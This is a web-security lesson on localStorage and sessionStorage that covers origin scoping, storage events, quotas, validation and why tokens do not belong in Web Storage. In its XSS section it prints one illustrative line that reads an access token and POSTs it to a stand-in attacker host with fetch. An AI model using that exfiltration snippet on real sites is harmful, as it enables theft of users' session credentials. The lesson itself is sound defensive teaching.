# localStorage: client-side browser storage and security boundaries

## Learning objectives

After this lesson, learners will be able to:

1. Explain Web Storage and how `localStorage` stores data by origin.
2. Distinguish the lifecycle, scope, and data-sharing capabilities of `localStorage` versus `sessionStorage`.
3. Safely use `getItem`, `setItem`, `removeItem`, `clear`, and `key`.
4. Understand the `storage` event and how changes synchronize across tabs or browsing contexts.
5. Recognize synchronous limitations, quotas, access errors, and race conditions when multiple tabs write concurrently.
6. Explain why XSS can read and modify data in Web Storage.
7. Design storage for preferences and UI state without turning Web Storage into a credential store.
8. Test origin scoping, session lifetime, and storage events using Chrome DevTools.

> **Context:** The Browser Security module analyzes security boundaries between the browser, origins, cookies, and web applications to understand Same-Origin Policy, CORS, and isolation mechanisms; while practicing XSS, CSRF, and clickjacking defenses using CSP, Trusted Types, and security headers. This lesson focuses on Web Storage, specifically `localStorage`, `sessionStorage`, origin scoping, synchronization, and XSS risks.

## 1. What is Web Storage?

Web Storage is a browser-side API that allows JavaScript to store string key/value pairs. The two common storage areas are:

- `localStorage`: data is shared among same-origin documents within the same storage area and typically persists across browser restarts.
- `sessionStorage`: data is shared among same-origin documents within the same top-level browsing context, typically corresponding to a single tab or window for the duration of a page session.

Example of storing UI preferences:

    localStorage.setItem("app:theme", "dark");
    const theme = localStorage.getItem("app:theme");

Web Storage is suitable for preferences, filters, small UI state, and non-sensitive data. It is not a transactional database, not a secret vault, and should not be used to hold long-lived session tokens.

### Web Storage is not like cookies

| Characteristic | localStorage/sessionStorage | Cookie |
| --- | --- | --- |
| Readable from JavaScript | Yes, by same-origin scripts | Yes, except HttpOnly cookies |
| Automatically sent with HTTP requests | No | Yes, based on domain/path/SameSite/Secure |
| Capacity | Typically larger than cookies, though quota is browser-determined | Small, limited per cookie and domain |
| Scope | Origin; sessionStorage is further restricted by top-level browsing context | Domain/host, path, and cookie attributes |
| Lifecycle | localStorage is typically long-lived; sessionStorage follows the page session | Per Expires/Max-Age or session cookie |
| Protected against XSS reading data | No | HttpOnly prevents JavaScript from reading cookies |
| CSRF | Not automatically sent with requests, so does not create cookie-style CSRF by itself | Requires SameSite and appropriate CSRF defenses |

Web Storage does not attach data to requests automatically. The application must explicitly read values and decide whether to send them. This reduces some cookie-style automatic CSRF risks, but does not make stored data safe from XSS.

## 2. Origin scoping: which origin does data belong to?

`localStorage` is partitioned by origin. An origin is the tuple:

**scheme + host + port**

For example, the following URLs are same-origin:

    https://shop.example.test/
    https://shop.example.test/products
    https://shop.example.test/account/settings

The path does not participate in the origin. The pages above share `localStorage`.

The following URLs are different origins:

    http://shop.example.test
    https://shop.example.test
    https://admin.example.test
    https://shop.example.test:8443

Different scheme, host, or port results in different storage areas. Therefore:

- HTTP cannot read HTTPS's `localStorage`.
- The `admin` subdomain cannot read `shop`'s `localStorage`.
- A service running on port 8443 cannot read storage from the default port.
- Same origin with different paths still shares storage.

Default ports are normalized according to the scheme. For example, `https://shop.example.test` and `https://shop.example.test:443` are same-origin under URL rules; `http://shop.example.test` and `https://shop.example.test` remain different.

### localStorage is not shared across subdomains

Suppose:

    https://app.example.test
    https://api.example.test

Both hosts share a parent domain but have different origins. JavaScript on `app.example.test` cannot read `localStorage` of `api.example.test`.

Using the legacy `document.domain` mechanism to relax certain same-origin checks does not turn `localStorage` into a shared storage area between two origins.

### CORS does not grant permission to read localStorage

CORS allows or denies JavaScript from reading certain cross-origin network responses. CORS does not grant access to another origin's Web Storage. To share data across applications on different origins, use authenticated APIs/backends or a controlled data exchange protocol such as `postMessage`.

### Note on storage partitioning

Origin scope is the baseline model of Web Storage. Modern browsers may also partition or restrict storage in third-party contexts by top-level site and anti-tracking policies. Therefore, third-party iframes should not assume their `localStorage` is always shared identically when embedded under different parent websites.

Do not use third-party storage as a cross-site synchronization channel without verifying actual browser and privacy policy behavior.

## 3. Methods of localStorage

Both `localStorage` and `sessionStorage` implement the `Storage` interface with the following primary properties and methods:

| API | Effect |
| --- | --- |
| setItem(key, value) | Writes a key/value pair |
| getItem(key) | Reads a value; returns null if the key does not exist |
| removeItem(key) | Deletes a key |
| clear() | Deletes all keys in the current storage area |
| key(index) | Gets the key name at index |
| length | Number of stored keys |

Example:

    localStorage.setItem("app:theme", "dark");
    localStorage.setItem("app:sidebar", "collapsed");

    const theme = localStorage.getItem("app:theme");
    console.log(theme); // "dark"

    localStorage.removeItem("app:sidebar");

    console.log(localStorage.length);
    console.log(localStorage.key(0));

### Values are always strings

Web Storage stores keys and values as strings. If an object is passed directly:

    localStorage.setItem("profile", { name: "An" });

JavaScript converts the object into a plain string like `[object Object]`, not JSON. Serialize explicitly:

    const preferences = {
      theme: "dark",
      compactMode: true
    };

    localStorage.setItem(
      "app:preferences",
      JSON.stringify(preferences)
    );

    const raw = localStorage.getItem("app:preferences");
    const restored = raw === null ? null : JSON.parse(raw);

Never call `JSON.parse` without error handling: data may be stale, truncated, modified via DevTools, or written by a different version of the application.

### Keys should be namespaced

Instead of generic keys:

    theme
    user
    settings

use namespaced and versioned names:

    shop:v1:preferences
    shop:v1:cart-view
    shop:v1:last-filter

Namespacing reduces collisions when multiple applications share an origin. If multiple apps share a host, agree on ownership; `localStorage` has no automatic namespacing by path or frontend bundle.

## 4. How do localStorage and sessionStorage differ?

| Characteristic | localStorage | sessionStorage |
| --- | --- | --- |
| Baseline scope | Origin | Origin + top-level browsing context |
| Shared across independent tabs | Yes, if same origin and same storage area | No |
| Page reload | Data persists | Data persists |
| Closing tab/window | Data typically persists | Page session ends when tab/window closes |
| Opening a new tab | Same origin reads shared storage area | Gets a separate session area |
| Storage event | Can notify other documents in the same storage area | Only same-origin documents in the same top-level context |
| Common purpose | Preferences and long-lived non-sensitive state | Temporary state within a single tab/flow |

### sessionStorage is partitioned per tab

Two independent tabs opening the same URL typically have separate `sessionStorage`:

    Tab A: sessionStorage["step"] = "payment"
    Tab B: sessionStorage["step"] = "shipping"

Changes in Tab A do not overwrite Tab B's `sessionStorage` area.

One notable exception: when a new browsing context is opened with an opener, `sessionStorage` may initially be populated with a copy of the opener's state at creation time. Afterward, the two areas are separate; subsequent changes on one side do not automatically sync to the other. Do not rely on this initialization behavior as a critical data-sharing mechanism.

### sessionStorage is not a secret area

`sessionStorage` has a shorter lifetime than `localStorage`, but JavaScript running in the same origin can still read and modify it. XSS can steal data in `sessionStorage` while the tab exists.

Do not store access tokens, refresh tokens, or sensitive credentials in `sessionStorage` merely because it clears when closing the tab.

## 5. Lifecycle and data durability

### localStorage

`localStorage` typically persists across:

- Page reloads.
- Navigating to other pages of the same origin.
- Closing and reopening the tab.
- Closing and restarting the browser.

However, do not treat this as a guarantee of permanent storage. Data can be lost when:

- The user clears website/browser data.
- The user browses in private/incognito mode and ends the private session.
- Browser or device policies block storage.
- The browser evicts data due to quota or storage management conditions.
- The application explicitly deletes or migrates data.

### sessionStorage

`sessionStorage` lives within the tab/window's page session:

- Reloading and restoring the page within the same page session usually keeps data.
- Navigating within the same tab retains the `sessionStorage` area for the corresponding origin.
- New tabs have separate sessions.
- Closing the tab/window ends the page session under normal behavior.

Browser session restore may restore tabs and related state; do not design security logic assuming every tab close/reopen strictly wipes data.

## 6. Storage event: synchronizing across tabs

When one document changes `localStorage`, other documents using the same storage area can receive the `storage` event:

    window.addEventListener("storage", (event) => {
      console.log("key:", event.key);
      console.log("old:", event.oldValue);
      console.log("new:", event.newValue);
      console.log("url:", event.url);
    });

Key points:

- The event is dispatched to other documents, not to the document that performed the write.
- For `localStorage`, same-origin tabs/documents sharing the same storage area can receive the event.
- For `sessionStorage`, the event is only dispatched to same-origin documents within the same top-level browsing context, such as an iframe in the same tab; independent tabs do not receive the event.
- Events are processed asynchronously, not as a synchronous function call to another tab.

### Properties of StorageEvent

| Property | Meaning |
| --- | --- |
| key | The modified key; null on clear() |
| oldValue | Value before modification; null if the key did not previously exist |
| newValue | New value; null on removeItem() or clear() |
| url | URL of the document that performed the change |
| storageArea | The modified Storage object, typically localStorage or sessionStorage |

Example updating the UI when another tab changes the theme:

    window.addEventListener("storage", (event) => {
      if (event.storageArea !== localStorage) return;
      if (event.key !== "shop:v1:preferences") return;

      const preferences = parsePreferences(event.newValue);
      if (!preferences) return;

      applyTheme(preferences.theme);
    });

In production code, handle cases where storage is inaccessible and validate data before use. Do not trust an event payload solely because it came from a same-origin tab.

### When does a storage event not fire?

- The document performing the write does not receive an event for its own operation.
- Calling `setItem` with an unchanged value may not trigger an event.
- Calling `removeItem` on a non-existent key produces no change.
- Calling `clear()` when storage is already empty has no change to notify.
- Closed tabs or inactive documents will not process the event.

### Synchronization does not mean transaction

Storage events notify tabs that data changed. They do not provide transactions, locks, or business ordering guarantees across multiple operations.

Example of two tabs incrementing a counter:

    const current = Number(localStorage.getItem("counter") || "0");
    localStorage.setItem("counter", String(current + 1));

If both tabs read the value `4` before either writes, both may write `5`. One increment is lost. This is a read-modify-write race condition.

Do not use `localStorage` as a financial, inventory, or sequence counter or for data requiring consistency. Use a backend or an appropriate IndexedDB transaction.

## 7. localStorage is a synchronous API

Operations `getItem`, `setItem`, `removeItem`, and `clear` are synchronous. JavaScript must wait for the operation to complete before executing the next statement.

For small amounts of data, operations are usually fast. However, reading/writing many keys or large strings on the main thread can cause UI jank, especially on low-end devices.

Recommendations:

- Store only small data needing simple access.
- Do not store blobs, videos, images, or large caches in `localStorage`.
- Do not read/write repeatedly inside animation frames or render loops.
- Cache parsed values in memory when appropriate.
- Use IndexedDB for large data, complex structures, or asynchronous/transactional operations.

`localStorage` has no multi-step transactions. If you need to update multiple records consistently, choose storage with transactions rather than building locks out of keys.

## 8. Quotas and access errors

Web Storage capacity depends on the browser, profile, privacy policies, and environment. Do not assume a fixed quota across all browsers.

Potential error conditions:

- Accessing `window.localStorage` throws `SecurityError`.
- `setItem` throws `QuotaExceededError` when exceeding quota or when the browser disallows writing.
- Private browsing or organizational policies restrict storage capability.
- Non-tuple origins, such as certain opaque origins, have no usable `localStorage`.
- `file:` resources have inconsistent non-standardized behavior; do not rely on `localStorage` on file URLs.

### Wrap storage operations in try/catch

Even when reading the `localStorage` property, browsers can throw in certain environments. Retrieve storage defensively:

    function getLocalStorage() {
      try {
        return window.localStorage;
      } catch (error) {
        return null;
      }
    }

Writing data:

    function savePreference(key, value) {
      const storage = getLocalStorage();
      if (!storage) return false;

      try {
        storage.setItem(key, value);
        return true;
      } catch (error) {
        if (error.name === "QuotaExceededError") {
          console.warn("Insufficient quota to save preference");
        }
        return false;
      }
    }

Do not let storage errors break the entire application. For preference data, you can fall back to default values in memory.

## 9. XSS risk: any same-origin script can read storage

This is the most critical security risk of `localStorage` and `sessionStorage`.

If a page has XSS, an attacker can run JavaScript in the application's origin. That code can read:

    const token = localStorage.getItem("access-token");

and exfiltrate the data:

    fetch("https://attacker.example/collect", {
      method: "POST",
      body: token
    });

The snippet only illustrates the risk. Once an attacker executes JavaScript in the origin, the same-origin policy does not prevent that script from reading that origin's Web Storage.

### Why are HttpOnly cookies different from localStorage?

JavaScript cannot read cookies with the `HttpOnly` attribute via `document.cookie`. Thus, `HttpOnly` helps reduce the risk of an attacker directly stealing a session identifier via XSS.

However:

- XSS can still perform actions on behalf of the user within the compromised page.
- Cookies are automatically sent with requests, so `SameSite` and appropriate CSRF defenses are required.
- `HttpOnly` does not fix XSS; it only mitigates some consequences of credential theft.

For web applications with a backend, consider session cookies configured with `Secure`, `HttpOnly`, appropriate `SameSite`, and CSRF protection. A Backend-for-Frontend (BFF) architecture can keep access/refresh tokens on the server rather than exposing them to JavaScript.

### Do not store long-lived credentials in Web Storage

Avoid storing:

- Passwords.
- Session IDs or bearer tokens.
- Long-lived access tokens.
- Refresh tokens.
- High-privilege API keys.
- Payment information or sensitive personal data.

Encrypting tokens before writing to `localStorage` generally does not solve XSS if the decryption key is also accessible to the page's JavaScript. Base64 is merely encoding, not encryption.

`sessionStorage` has a shorter lifecycle but is still readable by XSS. Do not treat it as a secure credential store.

## 10. Data in storage must always be treated as untrusted

Users can modify `localStorage` via DevTools. Other same-origin scripts, extensions, or XSS can also modify the data. Therefore, never use storage values as proof of authorization.

Bad example:

    if (localStorage.getItem("isAdmin") === "true") {
      showAdminPanel();
    }

Hiding an admin button on the client does not grant or enforce admin privileges. The backend must verify permissions on every request.

### Validate data upon reading

For example, only accept themes from an allowlist:

    function parseTheme(raw) {
      if (raw !== "light" && raw !== "dark") {
        return "light";
      }
      return raw;
    }

For JSON, validate structure and limits:

    function parsePreferences(raw) {
      if (typeof raw !== "string" || raw.length > 4096) {
        return null;
      }

      try {
        const value = JSON.parse(raw);
        if (!value || typeof value !== "object" || Array.isArray(value)) {
          return null;
        }

        const theme = value.theme === "dark" ? "dark" : "light";
        const compactMode = value.compactMode === true;

        return { theme, compactMode };
      } catch {
        return null;
      }
    }

Do not pass strings read from storage into `innerHTML`, `eval`, or `Function`. To display text, use `textContent`. To generate HTML, use static templates and safe DOM APIs or an appropriate sanitizer.

### JSON is not a security layer

`JSON.stringify`/`parse` only converts data formats. It does not authenticate the source, does not encrypt, does not prevent XSS, and does not guarantee schema compliance.

## 11. Key design, migration, and logout

### Use version in key or payload

When schemas change, a version can be stored:

    {
      "version": 2,
      "theme": "dark",
      "compactMode": true
    }

When reading:

1. Parse JSON inside `try/catch`.
2. Verify the version is supported.
3. Validate fields and size limits.
4. Migrate old data if migration is safe.
5. If data is invalid, delete only the keys owned by the application and use defaults.

Do not call `clear()` indiscriminately if multiple apps or micro-frontends share an origin. `clear()` wipes the entire storage area for that origin.

### Clear data on logout

If the application stores user-scoped preferences or caches, logout should remove user-scoped keys:

    localStorage.removeItem("shop:v1:user-preferences");
    sessionStorage.removeItem("shop:v1:checkout-draft");

If using server-side cookies/sessions, logout must also revoke or terminate the session on the backend. Deleting a key in the browser does not destroy the server session.

Other tabs may listen for storage events to update the UI or redirect to the login screen. This is UI synchronization; the server remains the authority confirming that the session has expired.

### Avoid leaking the previous user's data to the next user

On shared devices:

- Clear caches and personal data on logout.
- Namespace data by user ID if caching really needs to persist, but never use IDs as authorization.
- Do not display stale data before verifying the current session.
- Be careful with stale tabs left open after an account switch.

## 12. Synchronizing across tabs: storage event and BroadcastChannel

`localStorage` is suited for simple, infrequent synchronization. For example, another tab changing the theme:

    window.addEventListener("storage", (event) => {
      if (event.key !== "shop:v1:theme") return;
      const theme = event.newValue === "dark" ? "dark" : "light";
      applyTheme(theme);
    });

If frequent messaging, structured payloads, or avoiding disk writes is needed, consider `BroadcastChannel`:

    const channel = new BroadcastChannel("shop-ui");

    channel.postMessage({
      type: "theme-changed",
      theme: "dark"
    });

    channel.addEventListener("message", (event) => {
      if (event.data?.type !== "theme-changed") return;
      if (event.data.theme !== "light" && event.data.theme !== "dark") return;
      applyTheme(event.data.theme);
    });

`BroadcastChannel` is also simply a communication channel among contexts permitted to connect under browser origin/storage partition rules. It is not an authenticated channel, and payloads still require validation.

Close the channel when no longer needed:

    channel.close();

Do not use storage events or `BroadcastChannel` as a source of truth for access permissions, balances, payment status, or server sessions.

## 13. Practicing with Chrome DevTools

Perform this on a local/staging application you control. Do not enter real tokens or personal data into the lab.

### Step 1 — Inspect localStorage

1. Open the application's HTTPS page.
2. DevTools -> Application -> Storage -> Local Storage.
3. Select the current origin.
4. Add a test key and observe the value.
5. Reload the page and confirm the key persists.

In the Console:

    localStorage.setItem("lab:message", "hello");
    localStorage.getItem("lab:message");

### Step 2 — Test origin scoping

1. Open the same host at a different path.
2. Confirm the key is still readable.
3. Open a different subdomain or different port.
4. Confirm it uses a different storage area.
5. Test HTTP and HTTPS in a test environment; confirm different schemes create different storage areas.

Do not modify production website data while practicing.

### Step 3 — Compare sessionStorage

1. In Tab A, write the `sessionStorage` key `lab:tab`.
2. Reload Tab A and confirm the key remains.
3. Open the same-origin URL in an independent Tab B.
4. Confirm Tab B does not have that key.
5. Close Tab A and open a new tab; confirm the old page session is gone under normal behavior.

### Step 4 — Observe storage events

In two same-origin tabs, run a listener in Tab B:

    window.addEventListener("storage", (event) => {
      console.log(event.key, event.oldValue, event.newValue, event.url);
    });

In Tab A:

    localStorage.setItem("lab:sync", "updated");

Tab B receives the event; Tab A does not receive an event for its own operation.

Test `removeItem` and `clear` in a dedicated lab origin to observe `newValue`/`key`.

### Step 5 — Observe XSS risk

Do not run data-exfiltration payloads. Simply verify read access in the lab page:

    localStorage.setItem("lab:visible", "not-a-secret");
    console.log(localStorage.getItem("lab:visible"));

Observe that page scripts can read the value. This is why credentials or secrets must not be stored in Web Storage.

### Test matrix

| Test case | Setup | Expected result |
| --- | --- | --- |
| Same origin, different path | Two URLs with same scheme/host/port | Share localStorage |
| Different scheme | HTTP and HTTPS | Different storage areas |
| Different host | app and admin subdomains | Different storage areas |
| Different port | Same host, different port | Different storage areas |
| Two tabs localStorage | Same origin | See shared data; other tab receives storage event |
| Two tabs sessionStorage | Same origin, independent tabs | Separate storage areas |
| Reload sessionStorage | Same tab | Data typically persists |
| Close tab | Page session ends | sessionStorage no longer present in new tab |
| Blocked storage | Relevant browser policy/private mode | Access or writes may throw errors |
| Quota exceeded | Write overly large data in lab | Catch error and safely fall back |
| Corrupted JSON data | Write invalid JSON string | Parser rejects it, app uses default |
| XSS within origin | Lab script reads a test key | Same-origin script can read storage |

## 14. Common mistakes

| Mistake | Consequence | Fix |
| --- | --- | --- |
| Thinking localStorage is shared across subdomains | Misreading origin boundaries | Remember origin consists of scheme, host, and port |
| Using localStorage to store session tokens | XSS can read and exfiltrate the token | Use appropriate session architecture, consider HttpOnly cookies/BFF |
| Thinking sessionStorage is safer against XSS | Same-origin scripts can still read it | Do not store sensitive credentials in either area |
| Storing objects directly | Value converted to a useless string | Use JSON.stringify/parse and validate |
| JSON.parse without try/catch | Corrupted data crashes app flows | Handle parse errors and provide defaults |
| Trusting isAdmin in storage | Users can edit it via DevTools | Authorization must be decided by the backend |
| Calling clear() on shared origin | Deletes data of other applications | Only delete keys by namespace/ownership |
| Treating storage events as transactions | Race conditions and lost updates | Use backend or IndexedDB transactions |
| Writing large data repeatedly | Blocks main thread and causes UI stutter | Use IndexedDB or appropriate caching |
| Not catching QuotaExceededError | Storage errors propagate to UI | Wrap access and writes in try/catch |
| Using storage for cross-origin data | Blocked by origin boundary | Use authenticated APIs or message protocols |
| Trusting stored data as safe HTML | DOM XSS | Validate and use textContent/sanitizer |

## 15. Review questions

**Question 1.** Is `localStorage` shared by path or by origin?

**Answer:** By origin, which consists of scheme, host, and port. Different paths with the same origin share a storage area.

**Question 2.** Why can `https://app.example.test` not read `localStorage` of `https://admin.example.test`?

**Answer:** The hosts differ, making the two URLs different origins. The Same-Origin Policy prevents access to the other origin's storage.

**Question 3.** How does `sessionStorage` differ from `localStorage`?

**Answer:** `sessionStorage` is partitioned by origin and top-level browsing context, typically per tab/page session; `localStorage` is shared across same-origin documents in the same storage area and typically persists across browser restarts.

**Question 4.** Does the tab writing to `localStorage` receive a `storage` event for that operation?

**Answer:** No. Events are dispatched to other documents sharing the same storage area.

**Question 5.** Why should refresh tokens not be stored in `localStorage`?

**Answer:** Same-origin JavaScript can read the value. If XSS occurs, an attacker can extract the token and use it outside the browser. `sessionStorage` does not eliminate XSS risk either.

**Question 6.** Does `localStorage` guarantee transactions when two tabs increment a counter simultaneously?

**Answer:** No. Read-modify-write sequences can race and lose updates. Use transactional storage or a backend for data requiring consistency.

**Question 7.** Does `JSON.stringify` make data in storage secure?

**Answer:** No. It only serializes data. You still must validate upon reading and avoid passing untrusted strings into HTML/code.

## 16. Summary

`localStorage` stores string key/value pairs by origin and typically persists across page loads. `sessionStorage` is also origin-scoped but additionally bound to a top-level browsing context, usually a single tab/page session. `localStorage` can aid cross-tab synchronization via `storage` events; events are not sent back to the writing document and do not provide transactions.

Web Storage is synchronous, subject to quotas, and may be blocked by browser policies. Use it for small, non-sensitive data such as preferences; validate all data on read, catch access errors, and avoid clearing all storage on a shared origin.

The most important security takeaway: any JavaScript running in the same origin, including scripts injected via XSS, can read and modify Web Storage. Never store passwords, session IDs, access tokens, or refresh tokens in `localStorage`/`sessionStorage`. Enforce server-side authorization, prevent XSS, and choose an appropriate session architecture; `HttpOnly` cookies/BFF can reduce direct credential theft, though CSRF defenses and XSS prevention are still required.

## References

1. [WHATWG — HTML Standard: Web storage](https://html.spec.whatwg.org/multipage/webstorage.html): Specification for Storage, localStorage, sessionStorage, and storage events.
2. [MDN — Web Storage API](https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API): Concepts, methods, and storage events.
3. [MDN — Window.localStorage](https://developer.mozilla.org/en-US/docs/Web/API/Window/localStorage): Origin scoping, lifecycle, and access exceptions.
4. [MDN — Window.sessionStorage](https://developer.mozilla.org/en-US/docs/Web/API/Window/sessionStorage): Page session, tab scoping, and opener behavior.
5. [MDN — StorageEvent](https://developer.mozilla.org/en-US/docs/Web/API/StorageEvent): Event properties and document synchronization.
6. [OWASP — HTML5 Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html): Risks of storing session identifiers and sensitive data in browser storage.
